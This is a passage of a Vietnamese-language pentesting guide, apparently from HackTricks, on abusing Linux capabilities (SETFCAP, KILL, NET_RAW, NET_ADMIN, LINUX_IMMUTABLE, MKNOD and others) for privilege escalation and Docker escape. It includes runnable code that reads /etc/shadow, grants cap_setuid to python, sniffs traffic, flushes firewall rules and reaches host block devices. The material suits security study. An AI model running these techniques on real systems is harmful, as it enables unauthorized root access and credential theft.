```python
import os

# Replace values with real IDs from `id` / `getent group shadow`
LAB_UID = 1000
SHADOW_GID = 42

os.setgid(SHADOW_GID)
os.chown("/etc/shadow", LAB_UID, SHADOW_GID)
os.system("grep '^root:' /etc/shadow > /tmp/root.hash")
```

Cách này giúp tránh phải có quyền root đầy đủ trực tiếp và thường là đủ để chuyển hướng thông qua việc tái sử dụng thông tin xác thực.

Nếu đã cài **docker** , bạn có thể **mạo danh** **nhóm docker** rồi lợi dụng nó để giao tiếp với [**socket docker** và leo thang đặc quyền](#writable-docker-socket).

## CAP_SETFCAP

**Capability này cho phép một tiến trình thiết lập các capability cho tệp**.<sup>[[14]](#references)</sup>

**Ví dụ với tệp nhị phân**

Nếu python có **capability** này, bạn có thể rất dễ lợi dụng nó để leo thang đặc quyền lên root:

```python:setcapability.py
import ctypes, sys

#Load needed library
#You can find which library you need to load checking the libraries of local setcap binary
# ldd /sbin/setcap
libcap = ctypes.cdll.LoadLibrary("libcap.so.2")

libcap.cap_from_text.argtypes = [ctypes.c_char_p]
libcap.cap_from_text.restype = ctypes.c_void_p
libcap.cap_set_file.argtypes = [ctypes.c_char_p,ctypes.c_void_p]

#Give setuid cap to the binary
cap = 'cap_setuid+ep'
path = sys.argv[1]
print(path)
cap_t = libcap.cap_from_text(cap)
status = libcap.cap_set_file(path,cap_t)

if(status == 0):
    print (cap + " was successfully added to " + path)
```

```bash
python setcapability.py /usr/bin/python2.7
```

> [!WARNING]
> Tập capability mới được ghi vào tệp sẽ thay thế tập trước đó; nếu sau đó chương trình hỗ trợ được thực thi chỉ với các capability mới, nó có thể không còn giữ `CAP_SETFCAP` để cập nhật một tệp khác.<sup>[[14]](#references)[[25]](#references)</sup>

Khi có [capability SETUID](linux-capabilities.md#cap_setuid), bạn có thể xem phần tương ứng để biết cách leo thang đặc quyền.

**Ví dụ với môi trường (thoát khỏi Docker)**

Tập capability mặc định được tài liệu Docker ghi nhận có bao gồm **CAP_SETFCAP**, nhưng tập thực tế phụ thuộc vào cấu hình runtime.<sup>[[19]](#references)</sup>
Bạn có thể kiểm tra capability của tiến trình bằng cách:

```bash
cat /proc/`pidof bash`/status | grep Cap
CapInh: 00000000a80425fb
CapPrm: 00000000a80425fb
CapEff: 00000000a80425fb
CapBnd: 00000000a80425fb
CapAmb: 0000000000000000

capsh --decode=00000000a80425fb
0x00000000a80425fb=cap_chown,cap_dac_override,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_chroot,cap_mknod,cap_audit_write,cap_setfcap
```

Capability này cho phép ghi các capability cho tệp, nhưng tự nó không cấp các capability đó cho tiến trình hiện tại hoặc bỏ qua các quy tắc về tệp, tập giới hạn capability và không gian tên được áp dụng khi thực thi tệp.<sup>[[14]](#references)</sup>

```bash
getcap /usr/bin/gdb
/usr/bin/gdb = cap_sys_ptrace,cap_sys_admin+eip

setcap cap_sys_admin,cap_sys_ptrace+eip /usr/bin/gdb

/usr/bin/gdb
bash: /usr/bin/gdb: Operation not permitted
```

Các capability được phép của tệp bị giới hạn bởi tập giới hạn capability của tiến trình, còn bit effective của tệp quyết định liệu tập capability được phép của tệp có được đưa vào tập effective của tiến trình hay không. Đó là lý do việc thêm capability vào tệp không tự động khiến mọi capability được yêu cầu đều có thể sử dụng khi thực thi.<sup>[[14]](#references)</sup>

## CAP_SYS_RAWIO

[**CAP_SYS_RAWIO**](https://man7.org/linux/man-pages/man7/capabilities.7.html) cung cấp một số thao tác nhạy cảm, bao gồm quyền truy cập vào `/dev/mem`, `/dev/kmem` hoặc `/proc/kcore`, sửa đổi `mmap_min_addr`, truy cập các lời gọi hệ thống `ioperm(2)` và `iopl(2)`, cùng nhiều lệnh đĩa khác. `FIBMAP ioctl(2)` cũng được bật thông qua capability này, và điều đó từng gây ra vấn đề trong [quá khứ](http://lkml.iu.edu/hypermail/linux/kernel/9907.0/0132.html). Theo trang hướng dẫn, capability này cũng cho phép người sở hữu thực hiện nhiều thao tác dành riêng cho thiết bị trên các thiết bị khác.<sup>[[14]](#references)</sup>

Điều này có thể hữu ích cho việc **leo thang đặc quyền** và **thoát khỏi Docker**.<sup>[[14]](#references)</sup>

Bản thân capability này không cung cấp một giao diện hữu ích. Để thoát khỏi container, ngoài ra còn cần một thiết bị hoặc tài nguyên trên máy chủ có thể truy cập, quyền của device-cgroup và hệ thống tệp, cùng một kỹ thuật phụ thuộc vào phần cứng và kernel cụ thể. Các cơ chế như hạn chế nghiêm ngặt `/dev/mem`, khóa kernel, ảo hóa, seccomp và chính sách LSM thường loại bỏ các đường truy cập chung. Trước tiên, hãy xác minh capability và mức độ lộ diện:

```bash
capsh --print | grep cap_sys_rawio
ls -l /dev/mem /dev/port 2>/dev/null
find /sys/bus/pci/devices -maxdepth 2 -name 'resource*' -ls 2>/dev/null
```

Nếu `/dev/mem` là giao diện đã được phê duyệt, một môi trường thử nghiệm dùng một lần có thể minh họa việc tiết lộ bộ nhớ nút xuyên ranh giới bằng cách đọc và băm một vùng được chọn từ sơ đồ phần cứng của môi trường đó:

```bash
approved_physical_address=<lab-provided-decimal-address>
approved_byte_count=<lab-provided-size>
dd if=/dev/mem of=/tmp/ht-rawio-proof.bin bs=1 \
  skip="${approved_physical_address}" count="${approved_byte_count}" status=none
wc -c /tmp/ht-rawio-proof.bin
sha256sum /tmp/ht-rawio-proof.bin
rm /tmp/ht-rawio-proof.bin
```

Đừng đoán vùng địa chỉ: việc đọc một số vùng MMIO có thể gây tác dụng phụ, và một địa chỉ hợp lệ trên nền tảng này có thể điều khiển phần cứng hoặc bộ nhớ kernel trên nền tảng khác. Việc sửa đổi bộ nhớ kernel hoặc điều khiển thiết bị đòi hỏi bằng chứng thử nghiệm được phê duyệt, dành riêng cho nền tảng; không có ví dụ ghi thô phổ quát nào là an toàn.

## CAP_KILL

**Capability này bỏ qua các bước kiểm tra quyền khi gửi tín hiệu đến tiến trình trong những trường hợp do kernel quy định**.<sup>[[14]](#references)</sup>

**Ví dụ với tệp nhị phân**

Giả sử tệp nhị phân **`python`** có capability này. Nếu bạn có thể **đồng thời sửa đổi một số cấu hình dịch vụ hoặc socket** (hoặc bất kỳ tệp cấu hình nào liên quan đến dịch vụ), bạn có thể cài cửa hậu vào đó, sau đó kết thúc tiến trình liên quan đến dịch vụ ấy và chờ tệp cấu hình mới được thực thi cùng với cửa hậu của bạn.

```python
#Use this python code to kill arbitrary processes
import os
import signal
pgid = os.getpgid(341)
os.killpg(pgid, signal.SIGKILL)
```

**Leo thang đặc quyền bằng kill**

Nếu bạn có capability kill và có một **chương trình Node đang chạy với quyền root** (hoặc bằng một người dùng khác), có thể bạn **gửi** cho nó **tín hiệu SIGUSR1** để khiến nó **mở trình gỡ lỗi Node** , qua đó bạn có thể kết nối.

```bash
kill -s SIGUSR1 <nodejs-ps>
# After an URL to access the debugger will appear. e.g. ws://127.0.0.1:9229/45ea962a-29dd-4cdd-be08-a6827840553d
```


{{#ref}}
../software-information/electron-cef-chromium-debugger-abuse.md
{{#endref}}


## CAP_NET_BIND_SERVICE

**Capability này cho phép liên kết với các cổng Internet dưới 1024.** Nó không trực tiếp cấp thêm quyền để leo thang đặc quyền.<sup>[[14]](#references)</sup>

**Ví dụ với tệp nhị phân**

Nếu **`python`** có capability này, nó có thể lắng nghe trên bất kỳ cổng nào và thậm chí kết nối từ cổng đó đến bất kỳ cổng nào khác (một số dịch vụ yêu cầu kết nối từ các cổng đặc quyền cụ thể).

{{#tabs}}
{{#tab name="Listen"}}

```python
import socket
s=socket.socket()
s.bind(('0.0.0.0', 80))
s.listen(1)
conn, addr = s.accept()
while True:
        output = connection.recv(1024).strip();
        print(output)
```

{{#endtab}}

{{#tab name="Connect"}}

```python
import socket
s=socket.socket()
s.bind(('0.0.0.0',500))
s.connect(('10.10.10.10',500))
```

{{#endtab}}
{{#endtabs}}

## CAP_NET_RAW

[**CAP_NET_RAW**](https://man7.org/linux/man-pages/man7/capabilities.7.html) cho phép tiến trình **tạo socket RAW và PACKET**, nhờ đó chúng có thể tạo và gửi các gói mạng tùy ý. Điều này có thể gây ra rủi ro bảo mật trong môi trường container hóa, chẳng hạn như giả mạo gói tin, chèn lưu lượng và vượt qua các biện pháp kiểm soát truy cập mạng. Kẻ xấu có thể lợi dụng điều này để can thiệp vào định tuyến của container hoặc xâm phạm bảo mật mạng của máy chủ, đặc biệt khi không có biện pháp bảo vệ tường lửa phù hợp. Ngoài ra, **CAP_NET_RAW** hỗ trợ các thao tác như ping thông qua yêu cầu ICMP RAW.<sup>[[14]](#references)</sup>

**Capability này có thể cho phép bắt gói tin bằng một giao diện socket phù hợp.** Nó không trực tiếp cấp thêm quyền để leo thang đặc quyền.<sup>[[14]](#references)</sup>

Để xác định khả năng lộ thông tin xác thực, hãy kiểm tra thêm rằng tài khoản hiện tại có thể chạy công cụ bắt gói tin với các capability hiệu lực, lưu lượng liên quan đi qua một giao diện hiển thị trong network namespace của tài khoản đó, và thông tin xác thực được gửi dưới dạng văn bản thuần. Ví dụ, thông tin xác thực HTTP Basic gửi qua HTTP không mã hóa có thể bị quan sát trên loopback nếu công cụ bắt gói tin truy cập được giao diện đó. Việc chuyển sang một tài khoản khác còn đòi hỏi thông tin xác thực thu thập được phải dùng được cho một danh tính khác; chỉ có file capability hoặc một yêu cầu đăng nhập hiển thị không chứng minh được rằng mật khẩu được dùng lại.

Trên máy chủ không dây, một công cụ kiểm tra WPS có thể thực thi như `reaver` với `CAP_NET_RAW` hiệu lực, cùng với một AP và giao diện ở chế độ giám sát hiển thị qua `iw dev`, là một dấu hiệu khác cần xem xét. Điều này **không** chứng minh có thể leo thang quyền: AP phải cung cấp xác thực WPS bằng mã PIN mà không khóa hiệu quả, có thể truy cập từ giao diện không dây và tiết lộ PSK; quyền trên máy chủ chỉ thay đổi nếu PSK đó được dùng lại cho một tài khoản. Việc liệt kê thụ động nên báo cáo các chế độ và khả năng của giao diện, chứ không phát thăm dò hay thử mã PIN. Xem [CERT/CC VU#723755](https://www.kb.cert.org/vuls/id/723755) về điểm yếu của mã PIN WPS và [tài liệu dự án Reaver](https://github.com/shift/reaver-wps) để biết cách công cụ hoạt động.

**Ví dụ với tệp nhị phân**

Nếu tệp nhị phân **`tcpdump`** có capability này, bạn sẽ có thể dùng nó để thu thập thông tin mạng.

```bash
getcap -r / 2>/dev/null
/usr/sbin/tcpdump = cap_net_raw+ep
```

Nếu **môi trường** cấp capability này, **`tcpdump`** cũng có thể dùng nó để nghe lén lưu lượng.<sup>[[14]](#references)</sup>

**Ví dụ thứ hai với tệp nhị phân**

Ví dụ sau là mã **`python2`** có thể hữu ích để chặn lưu lượng của giao diện "**lo**" (**localhost**). Mã này lấy từ bài thực hành "_Kiến thức cơ bản: CAP-NET_BIND + NET_RAW_" của [https://attackdefense.pentesteracademy.com/](https://attackdefense.pentesteracademy.com).<sup>[[1]](#references)</sup>

```python
import socket
import struct

flags=["NS","CWR","ECE","URG","ACK","PSH","RST","SYN","FIN"]

def getFlag(flag_value):
    flag=""
    for i in xrange(8,-1,-1):
        if( flag_value & 1 <<i ):
            flag= flag + flags[8-i] + ","
    return flag[:-1]

s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(3))
s.setsockopt(socket.SOL_SOCKET, socket.SO_RCVBUF, 2**30)
s.bind(("lo",0x0003))

flag=""
count=0
while True:
    frame=s.recv(4096)
    ip_header=struct.unpack("!BBHHHBBH4s4s",frame[14:34])
    proto=ip_header[6]
    ip_header_size = (ip_header[0] & 0b1111) * 4
    if(proto==6):
        protocol="TCP"
        tcp_header_packed = frame[ 14 + ip_header_size : 34 + ip_header_size]
        tcp_header = struct.unpack("!HHLLHHHH", tcp_header_packed)
        dst_port=tcp_header[0]
        src_port=tcp_header[1]
        flag=" FLAGS: "+getFlag(tcp_header[4])

    elif(proto==17):
        protocol="UDP"
        udp_header_packed_ports = frame[ 14 + ip_header_size : 18 + ip_header_size]
        udp_header_ports=struct.unpack("!HH",udp_header_packed_ports)
        dst_port=udp_header[0]
        src_port=udp_header[1]

    if (proto == 17 or proto == 6):
        print("Packet: " + str(count) + " Protocol: " + protocol + " Destination Port: " + str(dst_port) + " Source Port: " + str(src_port) + flag)
        count=count+1
```

## CAP_NET_ADMIN + CAP_NET_RAW

[**CAP_NET_ADMIN**](https://man7.org/linux/man-pages/man7/capabilities.7.html) cấp cho chủ thể khả năng **thay đổi cấu hình mạng**, bao gồm cài đặt tường lửa, bảng định tuyến, quyền socket và cài đặt giao diện mạng trong không gian tên mạng hiện tại. Nó cũng có thể bật chế độ hỗn tạp trên một giao diện trong không gian tên đó; điều này có thể làm lộ lưu lượng được gửi đến giao diện ấy, nhưng tự nó không cho phép nghe lén tùy ý các giao diện trong những không gian tên mạng khác.<sup>[[14]](#references)</sup>

Các thao tác này ảnh hưởng đến **không gian tên mạng hiện tại** của tiến trình. Việc kiểm soát trạng thái mạng của máy chủ đòi hỏi `--network=host`, Kubernetes `hostNetwork: true` hoặc một cơ chế riêng để tham gia không gian tên. Chỉ riêng `CAP_NET_RAW` không phải là một shell máy chủ đa năng, nhưng capability này từng là một phần trong một phương thức thoát biệt lập theo giao thức đã được ghi nhận, kết hợp theo chuỗi trong GCE trước đây gồm quyền root, không gian tên mạng của máy chủ, `CAP_NET_ADMIN`, `CAP_NET_RAW`, lưu lượng siêu dữ liệu dạng văn bản thuần và một yêu cầu có thể khai thác tranh chấp thời gian từ tác tử khách để chèn khóa SSH. Xem [GCP - Thoát khỏi Docker qua mạng](https://cloud.hacktricks.wiki/en/pentesting-cloud/gcp-security/gcp-privilege-escalation/gcp-network-docker-escape.html) để biết đầy đủ các điều kiện tiên quyết và những lưu ý về siêu dữ liệu HTTPS hiện nay.

**Ví dụ với tệp nhị phân**

Giả sử **tệp nhị phân python** có các capability này.

```python
#Dump iptables filter table rules
import iptc
import pprint
json=iptc.easy.dump_table('filter',ipv6=False)
pprint.pprint(json)

#Flush iptables filter table
import iptc
iptc.easy.flush_table('filter')
```

## CAP_LINUX_IMMUTABLE

**Capability này cho phép sửa đổi các cờ inode như immutable và append-only.** Nó không trực tiếp cấp quyền leo thang rộng hơn.<sup>[[14]](#references)</sup>

**Ví dụ với tệp nhị phân**

Nếu bạn phát hiện một tệp có thuộc tính immutable và python có capability này, bạn có thể **gỡ thuộc tính immutable để cho phép sửa đổi tệp:**

```python
#Check that the file is imutable
lsattr file.sh
----i---------e--- backup.sh
```

```python
# Python code to remove the immutable flag and allow modifications
import fcntl
import os
import struct

FS_IMMUTABLE_FL = 0x00000010
FS_IOC_GETFLAGS = 0x80086601
FS_IOC_SETFLAGS = 0x40086602

fd = os.open('/path/to/file.sh', os.O_RDONLY)
flags = struct.unpack('i', fcntl.ioctl(fd, FS_IOC_GETFLAGS, struct.pack('i', 0)))[0]
fcntl.ioctl(fd, FS_IOC_SETFLAGS, struct.pack('i', flags & ~FS_IMMUTABLE_FL))
os.close(fd)

with open('/path/to/file.sh', 'a') as f:
    f.write('New content for the file\n')
```

Các thao tác `FS_IOC_GETFLAGS` và `FS_IOC_SETFLAGS` đọc và cập nhật cờ inode; `FS_IMMUTABLE_FL` là cờ immutable được xóa trong ví dụ này.<sup>[[27]](#references)</sup>

> [!TIP]
> Lưu ý rằng thông thường thuộc tính immutable này được đặt và gỡ bằng cách dùng:
>
> ```bash
> sudo chattr +i file.txt
> sudo chattr -i file.txt
> ```

## CAP_SYS_CHROOT

[**CAP_SYS_CHROOT**](https://man7.org/linux/man-pages/man7/capabilities.7.html) cho phép thực thi lệnh gọi hệ thống `chroot(2)`, vốn có thể cho phép thoát khỏi môi trường giam giữ `chroot(2)` được thiết lập sơ sài bằng các kỹ thuật đã biết.<sup>[[11]](#references)[[14]](#references)</sup>

Đây là **khả năng thoát khỏi môi trường giam giữ chroot, không phải khả năng độc lập để thoát từ container ra máy chủ**. Nó không làm lộ hệ thống tệp của máy chủ hay vượt qua quyền truy cập của hệ thống tệp đó. Nếu thư mục gốc của máy chủ đã được gắn kết hoặc có thể truy cập qua `/proc/<pid>/root`, `chroot()` chỉ đặt cây thư mục hiện có đó làm thư mục gốc đường dẫn của tiến trình. Riêng việc thay đổi không gian tên mount bằng `setns(2)` đòi hỏi cả `CAP_SYS_CHROOT` và `CAP_SYS_ADMIN` trong không gian tên người dùng của tiến trình gọi, đồng thời cần `CAP_SYS_ADMIN` trong không gian tên người dùng sở hữu không gian tên mount đích.<sup>[[14]](#references)</sup>

- [Cách thoát khỏi các giải pháp chroot khác nhau](https://deepsec.net/docs/Slides/2015/Chw00t_How_To_Break%20Out_from_Various_Chroot_Solutions_-_Bucsay_Balazs.pdf).<sup>[[11]](#references)</sup>
- [chw00t: công cụ thoát chroot](https://github.com/earthquake/chw00t/)

## CAP_SYS_BOOT

[**CAP_SYS_BOOT**](https://man7.org/linux/man-pages/man7/capabilities.7.html) cho phép thực thi lệnh gọi hệ thống `reboot(2)` để khởi động lại hệ thống, bao gồm các lệnh như `LINUX_REBOOT_CMD_RESTART2`; nó cũng cho phép dùng `kexec_load(2)` và, kể từ Linux 3.17, `kexec_file_load(2)` lần lượt để nạp các kernel sự cố mới hoặc đã ký.<sup>[[14]](#references)</sup>

Trong không gian tên PID riêng tư, yêu cầu `reboot()` được hỗ trợ sẽ chấm dứt tiến trình init của không gian tên đó thay vì khởi động lại máy chủ. Do đó, để việc khởi động lại ảnh hưởng đến máy chủ, cần có không gian tên PID ban đầu, thường là thông qua việc dùng chung PID của máy chủ. Việc chiếm quyền điều khiển bằng kexec còn đòi hỏi một ảnh tương thích, syscall khả dụng và các chính sách lockdown cũng như chữ ký cho phép. Không kích hoạt một trong hai thao tác này trên máy chủ dùng chung chỉ để xác thực khả năng:

```bash
capsh --print | grep cap_sys_boot
readlink /proc/self/ns/pid /proc/1/ns/pid
command -v kexec 2>/dev/null
cat /sys/kernel/security/lockdown 2>/dev/null
```

## CAP_SYSLOG

[**CAP_SYSLOG**](https://man7.org/linux/man-pages/man7/capabilities.7.html) được tách khỏi **CAP_SYS_ADMIN** có phạm vi rộng hơn trong Linux 2.6.37, nhằm cấp riêng khả năng sử dụng lệnh gọi `syslog(2)`. Khả năng này cho phép xem địa chỉ kernel qua `/proc` và các giao diện tương tự khi cài đặt `kptr_restrict` là 1; cài đặt này kiểm soát việc để lộ địa chỉ kernel. Kể từ Linux 2.6.39, giá trị mặc định của `kptr_restrict` là 0, nghĩa là địa chỉ kernel được để lộ, mặc dù nhiều bản phân phối đặt giá trị này thành 1 (ẩn địa chỉ trừ với uid 0) hoặc 2 (luôn ẩn địa chỉ) vì lý do bảo mật.<sup>[[14]](#references)</sup>

Ngoài ra, **CAP_SYSLOG** cho phép truy cập đầu ra `dmesg` khi `dmesg_restrict` được đặt thành 1. Bất chấp những thay đổi này, **CAP_SYS_ADMIN** vẫn có thể thực hiện các thao tác `syslog` do tiền lệ lịch sử.<sup>[[14]](#references)</sup>

## CAP_MKNOD

[**CAP_MKNOD**](https://man7.org/linux/man-pages/man7/capabilities.7.html) mở rộng chức năng của lệnh gọi hệ thống `mknod` vượt ra ngoài việc tạo tệp thông thường, FIFO (pipe có tên) hoặc socket miền UNIX. Cụ thể, nó cho phép tạo các tệp đặc biệt, bao gồm:<sup>[[14]](#references)</sup>

- **S_IFCHR**: Tệp đặc biệt ký tự, là các thiết bị như thiết bị đầu cuối.
- **S_IFBLK**: Tệp đặc biệt khối, là các thiết bị như ổ đĩa.

Khả năng này hữu ích cho các tiến trình cần tạo tệp thiết bị, bao gồm thiết bị ký tự hoặc thiết bị khối.<sup>[[14]](#references)</sup>

Khả năng này nằm trong tập hợp khả năng mặc định được Docker tài liệu hóa; hãy xác minh cấu hình thực tế của môi trường chạy thay vì cho rằng mọi triển khai đều dùng cùng giá trị mặc định ([danh sách khả năng mặc định của Moby](https://github.com/moby/moby/blob/master/oci/caps/defaults.go#L6-L19)).<sup>[[19]](#references)</sup>

Để thoát khỏi container, `CAP_MKNOD` có thể tạo một nút thiết bị còn thiếu để tham chiếu đến thiết bị thực của máy chủ, nhưng nó **không** tạo ra thiết bị nền và **không** vượt qua bộ lọc cgroup thiết bị. Chuỗi khai thác hoàn chỉnh cần:

1. Có `CAP_MKNOD` hiệu lực trong không gian tên người dùng ban đầu, vì việc tạo thiết bị không được phân tách theo không gian tên.
2. Loại thiết bị khối hoặc ký tự cùng số major/minor chính xác của một thiết bị máy chủ thực.
3. Quyền của device-cgroup để mở thiết bị đó.
4. Trình đọc tương thích, có hỗ trợ hệ thống tệp, hoặc `CAP_SYS_ADMIN` để gắn kết hệ thống tệp khối.
5. Quyền của hệ thống tệp và LSM để tạo và sử dụng nút thiết bị.

Với một thiết bị khối thử nghiệm thuộc họ ext có số major/minor thực là `252:1`, có thể xác thực chỉ đọc như sau:

```bash
mknod /dev/ht-node-root b 252 1
ls -l /dev/ht-node-root
debugfs -R 'cat /etc/hostname' /dev/ht-node-root
rm /dev/ht-node-root
```

Thay các số bằng những giá trị được báo cáo bởi `/sys/class/block/<device>/dev`. Nếu tạo nút thiết bị thành công nhưng mở nó trả về `Operation not permitted`, device-cgroup vẫn đang chặn quyền truy cập. Đây là kết quả bình thường trong một container chỉ có `CAP_MKNOD` mặc định của Docker mà không được cấp quyền truy cập thiết bị rõ ràng.

Ngoài ra còn có một kỹ thuật **leo thang đặc quyền cục bộ cần hai điểm tựa** riêng biệt, không được nhầm lẫn với việc truy cập thiết bị trực tiếp từ container. Một tiến trình root trong container dùng chung user namespace ban đầu có thể tạo nút thiết bị khối, trong khi một shell không đặc quyền trên máy chủ với UID trùng khớp mở nút đó thông qua `/proc/<container-pid>/root`. Khi đó, thao tác mở được đánh giá theo cgroup của shell trên máy chủ, vì vậy việc device-cgroup của container từ chối không còn bảo vệ thiết bị nữa.<sup>[[7]](#references)</sup>

Bên trong container, hãy tạo nút thiết bị và giữ một tiến trình chạy với UID của điểm tựa sẵn có trên máy chủ:

```bash
host_uid=1000 # Replace with the UID of the existing unprivileged host shell.
mknod /dev/ht-node-root b 252 1 # Replace with the real host device numbers.
chown "$host_uid" /dev/ht-node-root
chmod 600 /dev/ht-node-root
bridge_user=$(getent passwd "$host_uid" | cut -d: -f1)
if [ -z "$bridge_user" ]; then
  useradd -u "$host_uid" -M htbridge
  bridge_user=htbridge
fi
su -s /bin/sh "$bridge_user" -c 'sleep 600'
```

Từ shell sẵn có trên máy chủ với UID đó, hãy xác định PID trên máy chủ của tiến trình container đang ngủ, rồi dùng thư mục gốc procfs của tiến trình đó làm đường dẫn đến thiết bị:

```bash
container_pid=<host-pid-of-the-matching-uid-process>
stat "/proc/${container_pid}/root/dev/ht-node-root"
debugfs -R 'cat /etc/hostname' "/proc/${container_pid}/root/dev/ht-node-root"
```

Chuỗi này đòi hỏi phải có cả hai điểm tựa, user namespace ánh xạ danh tính hoặc dùng chung, quyền duyệt qua `/proc/<pid>/root` mục tiêu, thiết bị thực có số major/minor chính xác và cgroup bên ngoài cho phép mở thiết bị. `hidepid`, quy tắc truy cập ptrace, LSM, hệ thống tệp không tương thích hoặc ánh xạ lại user namespace có thể khiến cách này thất bại. Kỹ thuật lịch sử này có giá trị chính vì nó giải thích cách `/proc/<pid>/root` có thể vượt qua hạn chế device-cgroup của *container* ; điều đó không có nghĩa là chỉ riêng `CAP_MKNOD` có thể thoát khỏi một container được cô lập bình thường.<sup>[[7]](#references)</sup>

### CAP_SETPCAP

Trên các kernel Linux hiện nay có hỗ trợ capabilities tệp, **`CAP_SETPCAP`** cho phép một luồng thêm các capability từ tập giới hạn của nó vào tập inheritable, loại bỏ capability khỏi tập giới hạn và thay đổi securebits. Nó không cho phép một tiến trình tùy ý cấp capability cho tiến trình khác; hành vi đó chỉ áp dụng cho các kernel trước 2.6.25 không hỗ trợ capabilities tệp.<sup>[[14]](#references)</sup>

Lệnh gọi hệ thống `capset()` có thể điều chỉnh các tập effective, permitted và inheritable của chính luồng đó, nhưng tập permitted mới không thể chứa capability nằm ngoài tập permitted hiện có, còn các cập nhật inheritable vẫn chịu những ràng buộc của kernel.<sup>[[14]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Tài liệu tham khảo

- [1] [AttackDefense (Pentester Academy) - Phòng thực hành leo thang đặc quyền bằng Linux capabilities](https://attackdefense.pentesteracademy.com)
- [2] [Hacker's Grimoire - Leo thang đặc quyền trên Linux](https://vulp3cula.gitbook.io/hackers-grimoire/post-exploitation/privesc-linux)
- [3] [Kiến thức cơ bản về container Linux: Capabilities](https://www.schutzwerk.com/en/43/posts/linux_container_capabilities/)
- [4] [Nhập môn Linux capabilities](https://linux-audit.com/linux-capabilities-101/)
- [5] [Tận dụng Linux Capabilities](https://www.linuxjournal.com/article/5737)
- [6] [Quá nhiều quyền năng](https://0xn3va.gitbook.io/cheat-sheets/container/escaping/excessive-capabilities#cap_sys_module)
- [7] [Lạm dụng quyền truy cập để gắn các mount namespace thông qua /proc/pid/root](https://labs.reversec.com/posts/2020/06/abusing-access-to-mount-namespaces-through-procpidroot)
- [8] [Linux Capabilities: Vì sao chúng tồn tại và cách chúng hoạt động](https://blog.container-solutions.com/linux-capabilities-why-they-exist-and-how-they-work)
- [9] [Tìm hiểu về Capabilities trong Linux](https://blog.ploetzli.ch/2014/understanding-linux-capabilities/)
- [10] [PoC vượt qua seccomp khi ptrace được cho phép](https://gist.github.com/thejh/8346f47e359adecd1d53)
- [11] [Cách thoát khỏi nhiều giải pháp chroot khác nhau](https://deepsec.net/docs/Slides/2015/Chw00t_How_To_Break%20Out_from_Various_Chroot_Solutions_-_Bucsay_Balazs.pdf)
- [12] [shocker.c - khai thác thoát khỏi Docker CAP_DAC_READ_SEARCH nguyên bản của Sebastian Krahmer](http://stealth.openwall.net/xSports/shocker.c)
- [13] [Docker breakout exploit analysis](https://medium.com/@fun_cuddles/docker-breakout-exploit-analysis-a274fff0e6b3)
- [14] [capabilities(7) - trang hướng dẫn sử dụng Linux](https://man7.org/linux/man-pages/man7/capabilities.7.html)
- [15] [proc_pid_status(5) - trang hướng dẫn sử dụng Linux](https://man7.org/linux/man-pages/man5/proc_pid_status.5.html)
- [16] [pam_cap(8) - trang hướng dẫn sử dụng Linux](https://man7.org/linux/man-pages/man8/pam_cap.8.html)
- [17] [capability.conf(5) - trang hướng dẫn Ubuntu](https://manpages.ubuntu.com/manpages/bionic/man5/capability.conf.5.html)
- [18] [systemd.exec(5) - trang hướng dẫn sử dụng Linux](https://man7.org/linux/man-pages/man5/systemd.exec.5.html)
- [19] [Chạy container - Tài liệu Docker](https://docs.docker.com/engine/containers/run/)
- [20] [docker container run - Docker Docs](https://docs.docker.com/reference/cli/docker/container/run)
- [21] [cap_text_formats(7) - trang hướng dẫn sử dụng Linux](https://man7.org/linux/man-pages/man7/cap_text_formats.7.html)
- [22] [getpcaps(8) - trang hướng dẫn sử dụng Linux](https://man7.org/linux/man-pages/man8/getpcaps.8.html)
- [23] [getcap(8) - trang hướng dẫn sử dụng Linux](https://man7.org/linux/man-pages/man8/getcap.8.html)
- [24] [amicontained](https://github.com/genuinetools/amicontained)
- [25] [setcap(8) - trang hướng dẫn sử dụng Linux](https://man7.org/linux/man-pages/man8/setcap.8.html)
- [26] [capsh(1) - trang hướng dẫn sử dụng Linux](https://man7.org/linux/man-pages/man1/capsh.1.html)
- [27] [ioctl_iflags(2) - trang hướng dẫn sử dụng Linux](https://man7.org/linux/man-pages/man2/ioctl_iflags.2.html)

{{#include ../../banners/hacktricks-training.md}}
